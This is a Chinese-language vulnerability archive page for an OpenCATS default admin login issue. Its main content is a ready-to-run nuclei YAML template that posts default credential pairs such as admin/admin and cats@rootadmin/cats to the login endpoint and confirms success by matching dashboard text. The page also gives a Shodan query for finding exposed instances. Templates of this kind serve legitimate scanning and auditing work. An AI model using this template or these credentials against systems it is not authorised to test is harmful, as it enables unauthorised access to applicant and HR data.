---
title: 'opencats-default-login: OpenCATS - Default Login'
cve: ''
severity: 高危
type: ''
vendor: opencats
product: OpenCATS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/opencats-default-login.yaml
biupoc_url: https://poc.biu.life/ti/w_d5VRVTHp4BFHRez5oaTd3ULsK5WUnZVHNeZ1l2fOnk-11YqQGVoq2qUq0xBjS8q4GAWI3cGeGMHsxl5JXRJA
references:
- https://forums.opencats.org/viewtopic.php?t=635
- https://documentation.opencats.org/installation/run-the-installer
- https://opencats-documentation.readthedocs.io/en/latest/install-windows.html
- https://s4e.io/tools/opencats-default-login-scanner
- https://www.forums.opencats.org/viewtopic.php?t=244
- https://github.com/opencats/OpenCATS/issues/53
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/others/opencats-default-login.yaml
- https://documentation.opencats.org/installation/install-on-windows
- https://ats.intranet.accel4.com/
- https://kenexoft.com/tools/hr/ats/
---

# opencats-default-login: OpenCATS - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/w_d5VRVTHp4BFHRez5oaTd3ULsK5WUnZVHNeZ1l2fOnk-11YqQGVoq2qUq0xBjS8q4GAWI3cGeGMHsxl5JXRJA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OpenCATS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

OpenCATS contains a default admin login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: opencats-default-login

info:
  name: OpenCATS - Default Login
  author: arafatansari
  severity: high
  description: OpenCATS contains a default admin login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:opencats:opencats:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 4
    shodan-query: title:"opencats"
    product: opencats
    vendor: opencats
  tags: default-login,opencats,vuln

http:
  - raw:
      - |
        POST /index.php?m=login&a=attemptLogin HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password={{password}}

    attack: pitchfork
    payloads:
      username:
        - admin
        - cats@rootadmin
        - john@mycompany.net
        - username
      password:
        - admin
        - cats
        - password
        - john99
    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '<title>OpenCATS - Home</title>'
          - 'CATS Administrator'
          - 'Dashboard'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a0047304502202dead00a383a833af1f294a3ffa0c0cd10a2cd9bf5bd08489e1551a5c9449e1a022100936a80d8f5cc7d254995850b3c6856cb51332765053aacdba7285ce702028b4e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_opencats-default-login-opencats-default-login.yaml`](../../pocs/2025/2025_opencats-default-login-opencats-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/opencats-default-login.yaml
- https://forums.opencats.org/viewtopic.php?t=635
- https://documentation.opencats.org/installation/run-the-installer
- https://opencats-documentation.readthedocs.io/en/latest/install-windows.html
- https://s4e.io/tools/opencats-default-login-scanner
- https://www.forums.opencats.org/viewtopic.php?t=244
- https://github.com/opencats/OpenCATS/issues/53
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/others/opencats-default-login.yaml
- https://documentation.opencats.org/installation/install-on-windows
- https://ats.intranet.accel4.com/
- https://kenexoft.com/tools/hr/ats/
